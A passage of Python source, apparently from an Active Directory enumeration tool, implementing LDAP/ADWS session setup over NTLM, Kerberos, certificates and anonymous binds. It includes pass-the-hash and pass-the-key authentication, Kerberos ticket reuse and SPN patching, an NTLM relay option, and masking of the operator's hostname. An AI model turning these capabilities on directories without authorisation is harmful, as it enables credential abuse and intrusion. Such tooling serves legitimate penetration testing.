						self.add_domain_connection(self.get_domain(), verify_alive=False)
					session_lock(self).interrupted = False
					logging.info("LDAP reconnection successful")
					success = True
				else:
					logging.warning("LDAP connection not functional after reconnection attempt")
					retry_count += 1

			except (ldap3.core.exceptions.LDAPSocketOpenError,
					ldap3.core.exceptions.LDAPSessionTerminatedByServerError,
					ldap3.core.exceptions.LDAPSocketSendError,
					ldap3.core.exceptions.LDAPSocketReceiveError,
					ldap3.core.exceptions.LDAPBindError) as e:
				logging.error(f"Reconnection error: {str(e)}")
				if getattr(self, 'use_kerberos', False):
					self.TGS = None
					err_upper = str(e).upper()
					if ('EXPIRED' in err_upper or 'TKT_EXPIRED' in err_upper) and (self.password or self.nthash or self.auth_aes_key):
						self.TGT = None
				retry_count += 1
			except Exception as e:
				logging.error(f"Unexpected error during reconnection: {str(e)}")
				if getattr(self, 'use_kerberos', False):
					self.TGS = None
					err_upper = str(e).upper()
					if ('EXPIRED' in err_upper or 'TKT_EXPIRED' in err_upper) and (self.password or self.nthash or self.auth_aes_key):
						self.TGT = None
				retry_count += 1

		if not success:
			logging.error("Maximum LDAP reconnection attempts reached")

		return success

	def close(self):
		if getattr(self, '_closing', False):
			return
		self._closing = True
		lock = session_lock(self)
		session = getattr(self, '_ldap_session', None)
		transport = getattr(session, 'socket', None)
		if transport is not None:
			try:
				transport.shutdown(socket.SHUT_RDWR)
			except OSError:
				pass
			finally:
				transport.close()
		if lock.acquire(timeout=1):
			try:
				if session is not None:
					try:
						if isinstance(session, ldap3.Connection):
							session.strategy.close()
						elif session.bound:
							session.unbind()
					except Exception:
						pass
				self._ldap_session = None
			finally:
				lock.release()
		else:
			logging.debug('LDAP shutdown stopped waiting for an active operation')

		if getattr(self, '_connection_pool', None) is not None:
			self._connection_pool.shutdown()
		if getattr(self, '_smb_pool', None) is not None:
			self._smb_pool.shutdown()
		for path in getattr(self, '_temp_cert_files', []):
			try:
				os.unlink(path)
			except OSError:
				pass

		if hasattr(self, 'relay_instance') and self.relay_instance:
			try:
				self.relay_instance.shutdown()
				del self.relay_instance
			except Exception as e:
				logging.error(f"Error shutting down relay server: {str(e)}")

		if getattr(self, 'wmi_conn', None) or getattr(self, 'dcom', None) or getattr(self, '_wmi_sessions', None):
			self.disconnect_wmi_session()

	@session_locked
	def init_ldap_session(self, ldap_address=None, use_ldap=False, use_gc_ldap=False, _retry_depth=0):
		if getattr(self, "_closing", False):
			raise ConnectionError("Connection is closing")
		self._cached_whoami = None
		if self.use_adws and self.use_simple_auth:
			raise ConnectionSetupError('SIMPLE authentication is not supported over ADWS. Use LDAP/LDAPS or NTLM/Kerberos')
		if _retry_depth > 3:
			raise ConnectionSetupError("Maximum LDAP session retry depth exceeded")
		if self.targetDomain and self.targetDomain.casefold() != (self.domain or '').casefold() and self.kdcHost:
			self.kdcHost = None

		if use_ldap:
			self.set_proto("ldap")
		elif use_gc_ldap:
			self.set_proto("gc")

		if self.use_kerberos:
			try:
				if ldap_address and is_ipaddress(ldap_address):
					dns_hosts = self.get_alt_server_info(address=ldap_address).get("dnsHostName")
					target = dns_hosts[0] if dns_hosts else None
					if not target:
						target = get_machine_name(ldap_address)
					self.kdcHost = self.kdcHost or target
				elif self.ldap_address is not None and is_ipaddress(self.ldap_address):
					dns_hosts = self.get_alt_server_info(address=self.ldap_address).get("dnsHostName")
					target = dns_hosts[0] if dns_hosts else None
					if not target:
						target = get_machine_name(self.ldap_address)
					self.kdcHost = self.kdcHost or target
				else:
					target = ldap_address or self.ldap_address
				if not self.domain and target is not None and is_valid_fqdn(target):
					self.domain = ".".join(target.split(".")[1:]) if "." in target else target
				# Fill in missing parts of the client identity from the ccache.
				if self.no_pass and (not self.username or not self.auth_domain):
					try:
						from impacket.krb5.ccache import CCache
						ccache = CCache.loadFile(os.environ['KRB5CCNAME'])
						if not self.username and len(ccache.principal.components) > 0:
							self.username = ccache.principal.components[0]['data'].decode('utf-8')
							logging.debug(f"Username retrieved from CCache: {self.username}")
						if not self.auth_domain:
							self.auth_domain = ccache.principal.realm['data'].decode('utf-8')
					except Exception:
						pass
			except Exception as e:
				logging.debug(f"Hostname lookup via LDAP/SMB failed ({e}); performing reverse DNS lookup")
				lookup_ip = ldap_address if (ldap_address and is_ipaddress(ldap_address)) else self.ldap_address
				target = ip2host(lookup_ip, nameserver=self.nameserver, timeout=5)
				if not target:
					logging.warning(f"Failed to get computer hostname. The domain probably does not support NTLM authentication. Skipping...")
					target = lookup_ip

			if not is_valid_fqdn(target):
				logging.error("Kerberos authentication requires FQDN instead of IP")
				raise ConnectionSetupError("Kerberos authentication requires FQDN instead of IP")
		else:
			if ldap_address:
				if is_valid_fqdn(ldap_address):
					target = host2ip(ldap_address, nameserver=self.nameserver, use_system_ns=self.use_system_ns)
				else:
					target = ldap_address
			elif self.ldap_address is not None:
				target = self.ldap_address
			else:
				target = self.domain
		
		if self.do_certificate:
			if self.use_adws:
				raise ConnectionSetupError("Certificate (--pfx) authentication is not supported over ADWS. Use LDAPS, LDAP, GC or GC-SSL")
			logging.debug("Using Schannel, trying to authenticate with provided certificate")

			try:
				key_file = tempfile.NamedTemporaryFile(delete=False)
				key_file.write(_lazy('key_to_pem')(self.key))
				key_file.close()
			except AttributeError as e:
				logging.error("Not a valid key file")
				raise ConnectionSetupError("Not a valid key file")

			try:
				cert_file = tempfile.NamedTemporaryFile(delete=False)
				cert_file.write(_lazy('cert_to_pem')(self.cert))
				cert_file.close()
			except AttributeError as e:
				logging.error(str(e))
				os.unlink(key_file.name)
				raise ConnectionSetupError(f"Not a valid certificate file: {str(e)}")

			for old_path in getattr(self, '_temp_cert_files', []):
				try:
					os.unlink(old_path)
				except OSError:
					pass
			self._temp_cert_files = [key_file.name, cert_file.name]
			logging.debug(f"Key File: {key_file.name}")
			logging.debug(f"Cert File: {cert_file.name}")
			tls = ldap3.Tls(
					local_private_key_file=key_file.name,
					local_certificate_file=cert_file.name,
					validate=ssl.CERT_NONE,
					version=ssl.PROTOCOL_TLS_CLIENT,
					ciphers="ALL:@SECLEVEL=0",
					ssl_options=[ssl.OP_ALL],
				)
			try:
				self.ldap_server, self.ldap_session = self.init_ldap_schannel_connection(target, tls)
			finally:
				for path in list(self._temp_cert_files):
					try:
						os.unlink(path)
					except OSError:
						pass
				self._temp_cert_files = []
			self.username = self._extract_username_from_whoami()
			server_domain = self._server_domain_from_info(self.ldap_server)
			if server_domain:
				self.domain = server_domain
			return self.ldap_server, self.ldap_session

		_anonymous = False
		if not self.username and not self.password and not self.nthash and not self.lmhash and not self.use_kerberos:
			if self.relay:
				target = f"ldaps://{self.ldap_address}" if self.use_ldaps else f"ldap://{self.ldap_address}"
				logging.info(f"[Relay] Targeting {target}")

				try:
					# Store the relay instance as a class attribute
					self.relay_instance = Relay(target, self.relay_host, self.relay_port, self.args)
					self.relay_instance.start()
				except PermissionError as e:
					if "Permission denied" in str(e):
						logging.error(f"[Relay] Permission denied when setting up relay server on port {self.relay_port}.")
						logging.error(f"[Relay] Try running with sudo or using a port above 1024 with --relay-port option.")
						raise ConnectionSetupError(f"Permission denied for relay server on port {self.relay_port}")
					else:
						# Re-raise any other permission errors
						raise

				self.ldap_session = self.relay_instance.get_ldap_session()
				self.ldap_server = self.relay_instance.get_ldap_server()
				if self.ldap_session is None or self.ldap_server is None:
					raise ConnectionSetupError("Relay aborted before establishing an LDAP session")
				self._relayed_session = True
				self._set_session_security_state()
				self.proto = self.relay_instance.get_scheme()

				# setting back to default
				self.relay = False
				self.username = self._extract_username_from_whoami()
				server_domain = self._server_domain_from_info(self.ldap_server)
				if server_domain:
					self.domain = server_domain
				return self.ldap_server, self.ldap_session
			else:
				logging.debug("No credentials supplied. Using ANONYMOUS access")
				_anonymous = True
		else:
			if self.relay:
				logging.warning("Credentials supplied with relay option. Ignoring relay flag...")

		def _bind(tls=None):
			if _anonymous:
				return self.init_ldap_anonymous(target, tls)
			auth_domain = self._bind_domain()
			if self.use_kerberos:
				return self.init_ldap_kerberos(target, tls, auth_domain, self.username, self.password, self.lmhash, self.nthash, self.auth_aes_key, self.kdcHost)
			return self.init_ldap_connection(target, tls, auth_domain, self.username, self.password, self.lmhash, self.nthash, auth_method=self.auth_method)

		if self.use_ldaps is True or self.use_gc_ldaps is True:
			try:
				self.ldap_server, self.ldap_session = _bind(self._ldaps_tls())
				self.username = self._extract_username_from_whoami()
				server_domain = self._server_domain_from_info(self.ldap_server)
				if server_domain:
					self.domain = server_domain
				return self.ldap_server, self.ldap_session
			except (ldap3.core.exceptions.LDAPSocketOpenError, ConnectionResetError) as tls_error:
				last_error = tls_error
				if not self._is_tcp_connect_failure(tls_error):
					try:
						logging.debug('TLS handshake failed, retrying with legacy TLS 1.0')
						self.ldap_server, self.ldap_session = _bind(self._ldaps_tls(legacy=True))
						self.username = self._extract_username_from_whoami()
						server_domain = self._server_domain_from_info(self.ldap_server)
						if server_domain:
							self.domain = server_domain
						return self.ldap_server, self.ldap_session
					except ConnectionSetupError:
						raise
					except Exception as legacy_error:
						last_error = legacy_error

				if getattr(self, '_explicit_tls_proto', False):
					proto_label = 'LDAPS' if self.use_ldaps else 'GC-SSL'
					raise ConnectionSetupError(
						f"Failed to connect using explicitly requested {proto_label} (refusing plaintext downgrade): {last_error}"
					) from last_error

				if self.use_ldaps:
					logging.debug('Error bind to LDAPS, trying LDAP')
					if getattr(self, 'port', None) == 636:
						self.port = None
					self.set_proto("ldap")
				elif self.use_gc_ldaps:
					logging.debug('Error bind to GC ssl, trying GC')
					if getattr(self, 'port', None) == 3269:
						self.port = None
					self.set_proto("gc")
				return self.init_ldap_session(ldap_address=ldap_address, _retry_depth=_retry_depth + 1)
		elif self.use_adws:
			self.ldap_server, self.ldap_session = self.init_adws_session(target=target)
			self._set_session_security_state()
			server_domain = self._server_domain_from_info(self.ldap_server)
			if server_domain:
				self.domain = server_domain
			return self.ldap_server, self.ldap_session
		else:
			self.ldap_server, self.ldap_session = _bind()
			self.username = self._extract_username_from_whoami()
			server_domain = self._server_domain_from_info(self.ldap_server)
			if server_domain:
				self.domain = server_domain
			return self.ldap_server, self.ldap_session

	def init_adws_session(self, target=None):
		target = target or self.ldap_address
		# Kerberos needs FQDN for SPN construction; use resolved hostname when target is IP
		if self.use_kerberos and is_ipaddress(target):
			target = self.get_alt_server_info(address=target).get('dnsHostName', [target])[0]
		self.ldap_server, self.ldap_session = self.init_adws_connection(
			target, self._bind_domain(), self.username, self.password, self.lmhash, self.nthash,
			aesKey=self.auth_aes_key or '', kdcHost=self.kdcHost,
			use_kerberos=self.use_kerberos, no_pass=self.no_pass,
		)
		return self.ldap_server, self.ldap_session

	def init_ldap_anonymous(self, target, tls=None):
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": target,
			"get_info": ldap3.DSA,
			"tls": tls,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		logging.debug(f"Connecting as ANONYMOUS to {ldap_server_kwargs['host']}, Port: {ldap_server_kwargs.get('port')}, SSL: {ldap_server_kwargs.get('use_ssl')}")
		self.ldap_server = ldap3.Server(**ldap_server_kwargs)
		self.ldap_session = self._new_ldap3_connection(self.ldap_server, receive_timeout=getattr(self.args, "ldap_timeout", 30))

		if not self.ldap_session.bind():
			try:
				self.ldap_session.unbind()
			except Exception:
				pass
			logging.info(f"Error binding to {self.proto}")
			raise ConnectionSetupError(f"Error binding to {self.proto}")

		base_dn = self.ldap_server.info.other['defaultNamingContext'][0]
		self.domain = dn2domain(self.ldap_server.info.other['defaultNamingContext'][0])
		if not self.ldap_session.search(base_dn, '(objectclass=*)', search_scope=ldap3.BASE, attributes=['1.1'], size_limit=1):
			try:
				self.ldap_session.unbind()
			except Exception:
				pass
			logging.warning(f"ANONYMOUS access not allowed for {self.domain}")
			logging.debug(self.ldap_server.info)
			raise ConnectionSetupError(f"ANONYMOUS access not allowed for {self.domain}")
		else:
			logging.info("Server allows ANONYMOUS access!")
			self._ensure_schema_info(self.ldap_server, self.ldap_session)
			self._set_session_security_state()
			
			# check if domain is empty
			if not self.domain or not is_valid_fqdn(self.domain):
				self.domain = dn2domain(self.ldap_server.info.other.get('rootDomainNamingContext')[0])
				self.username = "ANONYMOUS"
			
			return self.ldap_server, self.ldap_session

	@staticmethod
	def _tgt_realm(tgt):
		from impacket.krb5.asn1 import AS_REP
		from pyasn1.codec.der import decoder
		from pyasn1.error import PyAsn1Error
		try:
			return str(decoder.decode(tgt['KDC_REP'], asn1Spec=AS_REP())[0]['crealm'])
		except (PyAsn1Error, KeyError, TypeError):
			return None

	def patch_spn(self, creds, principal):
		from impacket.krb5.ccache import Credential, CountedOctetString
		from impacket.krb5.types import Principal
		from impacket.krb5 import constants

		logging.debug(f'Patching principal to {principal}')

		from pyasn1.codec.der import decoder, encoder
		from impacket.krb5.asn1 import TGS_REP, Ticket, seq_set_iter

		# Code is ~~based on~~ stolen from https://github.com/SecureAuthCorp/impacket/pull/1256
		tgs = creds.toTGS(principal)
		decoded_st = decoder.decode(tgs['KDC_REP'], asn1Spec=TGS_REP())[0]
		spn_part, realm_part = principal.rsplit('@', 1)
		spn_service, spn_host = spn_part.split('/', 1)
		seq_set_iter(decoded_st['ticket']['sname'], 'name-string', (spn_service, spn_host))
		decoded_st['ticket']['sname']['name-type'] = constants.PrincipalNameType.NT_SRV_INST.value
		decoded_st['ticket']['realm'] = realm_part

		new_creds = Credential(data=creds.getData())
		new_creds.ticket = CountedOctetString()
		new_creds.ticket['data'] = encoder.encode(decoded_st['ticket'].clone(tagSet=Ticket.tagSet, cloneValueFlag=True))
		new_creds.ticket['length'] = len(new_creds.ticket['data'])
		new_creds['server'].fromPrincipal(Principal(principal, type=constants.PrincipalNameType.NT_PRINCIPAL.value))

		return new_creds

	def _kerberos_transport_address(self, target):
		address = getattr(self, 'ldap_address', None)
		if address and is_ipaddress(address):
			return address
		dc_ip = getattr(self, 'dc_ip', None)
		if address and target.casefold() == address.casefold() and dc_ip and is_ipaddress(dc_ip):
			return dc_ip
		nameserver = getattr(self, 'nameserver', None)
		if nameserver:
			return host2ip(target, nameserver=nameserver, use_system_ns=getattr(self, 'use_system_ns', False), no_prompt=True) or target
		return target

	def _is_native_gssapi_available(self):
		cached = getattr(self, '_native_gssapi_supported', None)
		if cached is not None:
			return cached
		if importlib.util.find_spec('gssapi') is None:
			self._native_gssapi_supported = False
			return False
		return True

	def init_ldap_kerberos(self, target, tls=None, domain=None, username=None, password=None, lmhash=None, nthash=None, aesKey=None, kdcHost=None, sign_and_seal=None, channel_binding=None):
		from impacket.krb5.ccache import CCache
		from powerview.lib.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS
		from impacket.krb5.types import Principal
		from impacket.krb5 import constants
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": self._kerberos_transport_address(target),
			"get_info": ldap3.DSA,
			"use_ssl": True if self.use_gc_ldaps or self.use_ldaps else False,
			"tls": tls,
			"port": self.port,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		ldap_server = ldap3.Server(**ldap_server_kwargs)

		kdc_domain = getattr(self, 'domain', None)
		# Before the first bind, use the requested domain if the DC resolved under it.
		# -Server can also be a hostname, which is not a realm.
		service_domain = getattr(self, 'targetDomain', None)
		if not service_domain or not target.lower().endswith(f'.{service_domain}'):
			service_domain = kdc_domain or domain
		ccache = None
		has_in_memory_tickets = bool(
			self.TGT
			and domain
			and username
			and (self.TGS or not getattr(self, 'no_pass', False))
		)
		if not has_in_memory_tickets:
			try:
				ccache_name = os.getenv('KRB5CCNAME')
				if not ccache_name:
					raise Exception("No KRB5CCNAME environment present.")

				ccache = CCache.loadFile(ccache_name)
				if ccache is None:
					raise Exception("No credentials loaded from KRB5CCNAME")
				if domain is None or domain == '':
					domain = ccache.principal.realm['data'].decode('utf-8')
					service_domain = service_domain or domain
				if username is None or username == '':
					username = ccache.principal.components[0]['data'].decode('utf-8')

				krbtgt_principal = f'krbtgt/{domain.upper()}@{domain.upper()}'
				ldap_principal = f'ldap/{target.lower()}@{(service_domain or domain).upper()}'
				krbtgt_creds = ccache.getCredential(krbtgt_principal, anySPN=False)
				ldap_creds = ccache.getCredential(ldap_principal, anySPN=True)
				if krbtgt_creds is not None:
					self.TGT = krbtgt_creds.toTGT()
					logging.debug(f"Found TGT for {krbtgt_principal} in KRB5CCNAME, using as TGT")
				if ldap_creds is not None:
					self.TGS = ldap_creds.toTGS(ldap_principal)
					logging.debug(f"Found TGS for {ldap_principal} in KRB5CCNAME, using as TGS")
				if krbtgt_creds is None and ldap_creds is None:
					logging.debug("No TGT or TGS found in KRB5CCNAME")
			except FileNotFoundError as e:
				logging.error(str(e))
				ccache = None
			except Exception as e:
				ccache = None

		if not domain:
			raise ConnectionSetupError("Domain/realm is required for Kerberos authentication")
		if not service_domain:
			service_domain = domain

		lmhash = lmhash or ''
		nthash = nthash or ''

		if ccache is None or self.TGS is None:
			if not self.TGT:
				if not username or not (password or nthash or lmhash or aesKey):
					raise ConnectionSetupError("No Credentials provided. Can't request TGT without credentials.")

				logging.debug(f'Requesting TGT for {username}@{domain.upper()}')

				if lmhash != '' or nthash != '':
					if isinstance(lmhash, str) and len(lmhash) % 2:
						lmhash = '0' + lmhash
					if isinstance(nthash, str) and len(nthash) % 2:
						nthash = '0' + nthash
					try:
						if isinstance(lmhash, str):
							lmhash = unhexlify(lmhash)
						if isinstance(nthash, str):
							nthash = unhexlify(nthash)
					except (TypeError, ValueError):
						pass

				userName = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
				tgt, cipher, oldSessionKey, sessionKey = getKerberosTGT(userName, password, domain, lmhash, nthash, aesKey, kdcHost)
				self.TGT = {
					'KDC_REP': tgt,
					'cipher': cipher,
					'oldSessionKey': oldSessionKey,
					'sessionKey': sessionKey
				}
			
			if self.TGT is not None and '.' not in domain:
				# A NetBIOS domain is not a Kerberos realm: use the realm the KDC issued the TGT for,
				# otherwise the ldap3 user does not match the principal in the credential cache.
				realm = self._tgt_realm(self.TGT)
				if realm:
					if (service_domain or '').casefold() == domain.casefold():
						service_domain = realm
					if (kdc_domain or '').casefold() == domain.casefold():
						kdc_domain = realm
					domain = realm

			if self.TGT is not None and self.TGS is None:
				serverName = Principal(f'ldap/{target.lower()}', type=constants.PrincipalNameType.NT_SRV_INST.value)
				tgs, cipher, oldSessionKey, sessionKey = getKerberosTGS(serverName, kdc_domain or domain, kdcHost, self.TGT['KDC_REP'], self.TGT['cipher'], self.TGT['sessionKey'])
				self.TGS = {
					'KDC_REP': tgs,
					'cipher': cipher,
					'oldSessionKey': oldSessionKey,
					'sessionKey': sessionKey
				}
				ccache = CCache()
				ccache.fromTGS(tgs, oldSessionKey, sessionKey)

		use_ssl = bool(ldap_server.ssl)
		channel_binding_disabled = channel_binding is False or (channel_binding is None and not getattr(self, 'channel_binding', True))
		native_gssapi_available = self._is_native_gssapi_available()
		use_spnego_direct = (use_ssl and channel_binding_disabled) or not native_gssapi_available

		if ccache is None and not use_spnego_direct:
			ccache = CCache()
			if self.TGS and 'oldSessionKey' in self.TGS and 'sessionKey' in self.TGS:
				ccache.fromTGS(self.TGS['KDC_REP'], self.TGS['oldSessionKey'], self.TGS['sessionKey'])
			elif self.TGT and 'oldSessionKey' in self.TGT and 'sessionKey' in self.TGT:
				ccache.fromTGT(self.TGT['KDC_REP'], self.TGT['oldSessionKey'], self.TGT['sessionKey'])

		if ccache is not None:
			principal = f'ldap/{target.lower()}@{service_domain.upper()}'
			creds = ccache.getCredential(principal, anySPN=False)
			if creds:
				creds_server_lower = creds['server'].prettyPrint().lower().decode('utf-8')
				creds_server = creds['server'].prettyPrint().decode('utf-8')
				if creds_server_lower.split('@')[0] != creds_server.split('@')[0]:
					logging.debug('SPN not in lowercase, patching SPN')
					new_creds = self.patch_spn(creds, principal)
					self.TGS = new_creds.toTGS(principal)
					ccache.credentials.append(new_creds)
				else:
					logging.debug('SPN is good, no patching needed')
			else:
				logging.debug('TGS not found in KRB5CCNAME, looking for '
						'TGS with alternative SPN')
				creds = ccache.getCredential(principal, anySPN=True)
				if creds:
					logging.debug('Alternative TGS found, patching SPN')
					new_creds = self.patch_spn(creds, principal)
					self.TGS = new_creds.toTGS(principal)
					ccache.credentials.append(new_creds)

		logging.debug(f'LDAP binding parameters: server = {target} / user = {username} '
			   '/ Kerberos auth')

		ldap_connection_kwargs = {
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"server": ldap_server,
			"user": f"{username}@{domain.upper()}",
			"raise_exceptions": True,
			"authentication": ldap3.SASL,
			"sasl_mechanism": ldap3.KERBEROS,
			"sasl_credentials": (target,),
		}
		ldap_connection_kwargs.update(self._security_kwargs(use_ssl, ldap3.SASL, ldap3.KERBEROS, sign_and_seal=sign_and_seal, channel_binding=channel_binding))

		if use_spnego_direct:
			try:
				ldap_connection = self._new_ldap3_connection(**ldap_connection_kwargs)
			except ldap3.core.exceptions.LDAPInvalidValueError as e:
				raise ConnectionSetupError(str(e))
			fallback_args = (ldap_connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost, use_ssl, channel_binding)
			if use_ssl and channel_binding_disabled:
				logging.debug("Channel binding disabled, using the SPNEGO Kerberos bind")
			else:
				logging.debug("Native GSSAPI unavailable or previously failed, using the SPNEGO Kerberos bind")
			channel_bound = self._kerberos_spnego_fallback(*fallback_args)
			self._ensure_schema_info(ldap_server, ldap_connection)
			self._set_session_security_state(ldap_connection, channel_binding=channel_bound)
			return ldap_server, ldap_connection

		with tempfile.NamedTemporaryFile(delete=False) as temp_ccache:
			temp_ccache_path = temp_ccache.name
		try:
			ccache.saveFile(temp_ccache_path)
			ldap_connection_kwargs["cred_store"] = {'ccache': f'FILE:{temp_ccache_path}'}

			logging.debug('Connecting to LDAP with parameters:')
			for k, v in ldap_connection_kwargs.items():
				logging.debug(f'  {k}: {v}')
			try:
				ldap_connection = self._new_ldap3_connection(**ldap_connection_kwargs)
			except ldap3.core.exceptions.LDAPInvalidValueError as e:
				raise ConnectionSetupError(str(e))

			fallback_args = (ldap_connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost, use_ssl, channel_binding)
			try:
				ldap_connection.bind()
				channel_bound = use_ssl
				self._native_gssapi_supported = True
			except ldap3.core.exceptions.LDAPSocketOpenError as e:
				try:
					ldap_connection.unbind()
				except Exception:
					pass
				if tls:
					raise
				raise ConnectionSetupError(f"LDAP socket open error: {str(e)}")
			except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult:
				try:
					ldap_connection.unbind()
				except Exception:
					pass
				raise ConnectionSetupError(self._signing_required_error(ldap3.SASL))
			except ldap3.core.exceptions.LDAPAuthMethodNotSupportedResult:
				logging.warning("Server returns LDAPAuthMethodNotSupportedResult.")
				if is_proxychains():
					logging.warning("This might caused by gssapi is not supported via proxychains. Try to use https://github.com/hmgle/graftcp instead.")
				
				logging.warning("Falling back to the SPNEGO Kerberos bind")
				channel_bound = self._kerberos_spnego_fallback(*fallback_args)
				self._native_gssapi_supported = False
			except Exception as e:
				logging.warning(f"Kerberos native GSSAPI bind failed ({e}). Falling back to the SPNEGO Kerberos bind")
				channel_bound = self._kerberos_spnego_fallback(*fallback_args)
				self._native_gssapi_supported = False

			self._ensure_schema_info(ldap_server, ldap_connection)
			self._set_session_security_state(ldap_connection, channel_binding=channel_bound)
			return ldap_server, ldap_connection
		finally:
			try:
				os.unlink(temp_ccache_path)
			except OSError:
				pass

	def _kerberos_spnego_fallback(self, connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost, use_ssl, channel_binding=None):
		send_channel_binding = self._wants_channel_binding(use_ssl, channel_binding)
		login = lambda cb: self._kerberos_spnego_bind(connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost=kdcHost, useCache=self.no_pass, channel_binding=cb)
		try:
			return login(send_channel_binding)
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult:
			raise ConnectionSetupError(self._signing_required_error(ldap3.SASL))
		except _lazy('GSSError') as e:
			raise ConnectionSetupError(f"Kerberos sign and seal setup failed: {e}")
		except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
			if CHANNEL_BINDING_ERROR not in str(e):
				raise
			if send_channel_binding:
				logging.warning("Server rejected the Kerberos channel binding token. Retrying without channel binding")
				try:
					return login(False)
				except ldap3.core.exceptions.LDAPInvalidCredentialsResult as retry_error:
					if CHANNEL_BINDING_ERROR not in str(retry_error):
						raise
			raise ConnectionSetupError(self._channel_binding_required_error())

	def _ntlm_bind(self, session, domain, username, password, lmhash, nthash, security):
		try:
			return self._ntlm_spnego_bind(session, domain, username, password, lmhash, nthash, security)
		except (ldap3.core.exceptions.LDAPOperationResult, ldap3.core.exceptions.LDAPCommunicationError):
			raise
		except Exception as e:
			logging.debug(f"SPNEGO NTLM bind failed ({e}), falling back to Sicily NTLM bind")
			try:
				session.unbind()
			except Exception:
				pass
			return session.bind()

	def _ntlm_spnego_bind(self, session, domain, username, password, lmhash, nthash, security):
		from impacket.ntlm import getNTLMSSPType3, VERSION, hmac_md5, NTLMSSP_NEGOTIATE_SEAL, NTLMSSP_TARGET_TYPE_DOMAIN, NTLMSSP_TARGET_TYPE_SERVER

		if session.closed:
			session.open(read_server_info=False)
		channel_binding_value = b''
		if 'channel_binding' in security:
			peer_certificate = getattr(session.server.tls, 'peer_certificate', None)
			if peer_certificate:
				channel_binding_value = tls_channel_binding_token(peer_certificate)
		seal = 'session_security' in security

		# Same shape as a Windows LDAP client binding with explicit credentials (GSS-SPNEGO carrying raw NTLMSSP)
		version = VERSION()
		version['ProductMajorVersion'], version['ProductMinorVersion'], version['ProductBuild'] = WINDOWS_NTLM_VERSION
		negotiate = NTLMAuthNegotiate()
		negotiate['flags'] = WINDOWS_NTLM_NEGOTIATE_FLAGS if seal else WINDOWS_NTLM_NEGOTIATE_FLAGS & ~(NTLMSSP_NEGOTIATE_SIGN | NTLMSSP_NEGOTIATE_SEAL)
		negotiate['os_version'] = version
		negotiate_data = negotiate.getData()

		def sasl_bind(credentials):
			request = ldap3.operation.bind.bind_operation(session.version, ldap3.SASL, '', None, 'GSS-SPNEGO', credentials)
			session.sasl_in_progress = True
			try:
				return session.post_send_single_response(session.send('bindRequest', request, None))[0]
			finally:
				session.sasl_in_progress = False

		result = sasl_bind(negotiate_data)
		challenge = result.get('saslCreds') or b''
		if result['result'] != ldap3.core.results.RESULT_SASL_BIND_IN_PROGRESS or not challenge.startswith(b'NTLMSSP\x00'):
			raise ConnectionSetupError(f"Unexpected NTLM negotiate response: {result.get('description')}")

		lm = unhexlify(lmhash) if lmhash else ''
		nt = unhexlify(nthash) if nthash else ''
		authenticate, session_key = getNTLMSSPType3(negotiate, challenge, username, password or '', domain, lm, nt,
			use_ntlmv2=True, channel_binding_value=channel_binding_value, service='ldap', version=version)
		authenticate['flags'] = NTLMAuthChallenge(challenge)['flags'] & ~(NTLMSSP_TARGET_TYPE_DOMAIN | NTLMSSP_TARGET_TYPE_SERVER)
		# Read at bind time: CONNECTION.__init__ patches gethostname to hide the operator's real hostname
		authenticate['host_name'] = socket.gethostname().encode('utf-16le')
		authenticate['MIC'] = b'\x00' * 16
		authenticate['MIC'] = hmac_md5(session_key, negotiate_data + challenge + authenticate.getData())
		result = sasl_bind(authenticate.getData())
		if result['result'] != ldap3.core.results.RESULT_SUCCESS:
			return False

		session.bound = True
		if seal:
			session.ntlm_client = SpnegoNtlmSeal(authenticate['flags'], session_key)
		session.refresh_server_info()
		return True

	def _kerberos_spnego_bind(self, connection, target, user, password, domain='', lmhash='', nthash='', aesKey='', kdcHost=None, useCache=True, channel_binding=False):
		from powerview.lib.krb5.kerberosv5 import getKerberosType1

		if self.TGT or self.TGS:
			useCache = False
		seal = connection.session_security == ldap3.ENCRYPT

		# Ensure a clean connection for the SPNEGO bind (prior SASL attempt may
		# have left the socket in a bad state, e.g. after gssapi fallback)
		try:
			if not connection.closed:
				connection.unbind()
		except Exception:
			pass
		connection.open(read_server_info=False)

		channel_binding_value = None
		peer_certificate = getattr(connection.server.tls, 'peer_certificate', None) if connection.server.ssl else None
		if channel_binding and peer_certificate:
			channel_binding_value = tls_channel_binding_token(peer_certificate)
			logging.debug("Adding TLS channel binding token to the Kerberos authenticator")

		authenticator_time = datetime.now(timezone.utc)
		cipher, session_key, blob = getKerberosType1(
			user, password, domain, lmhash, nthash,
			aesKey=aesKey,
			TGT=self.TGT,
			TGS=self.TGS,
			targetName=target,
			kdcHost=kdcHost,
			useCache=useCache,
			dce_style=False,
			targetService='ldap',
			mutual_auth=seal,
			channel_binding_value=channel_binding_value,
			authenticator_time=authenticator_time,
		)

		request = ldap3.operation.bind.bind_operation(
			connection.version, connection.authentication, connection.user,
			None, 'GSS-SPNEGO', blob
		)

		connection.sasl_in_progress = True
		try:
			response = connection.post_send_single_response(connection.send('bindRequest', request, None))
		finally:
			connection.sasl_in_progress = False
		if response[0]['result'] != 0:
			raise ConnectionSetupError(
				f"Kerberos SPNEGO bind failed: {response[0].get('description') or response[0]}"
			)

		if seal:
			sasl_creds = response[0].get('saslCreds')
			if not sasl_creds:
				raise _lazy('GSSError')('Server did not return a Kerberos AP-REP token')
			context = _lazy('accept_ap_rep')(SPNEGO_NegTokenResp(sasl_creds)['ResponseToken'], cipher, session_key, authenticator_time)
			install_ldap_protection(connection, context, LDAP_SASL_BUFFER_SIZE)
		else:
			connection.session_security = None
		connection.bound = True
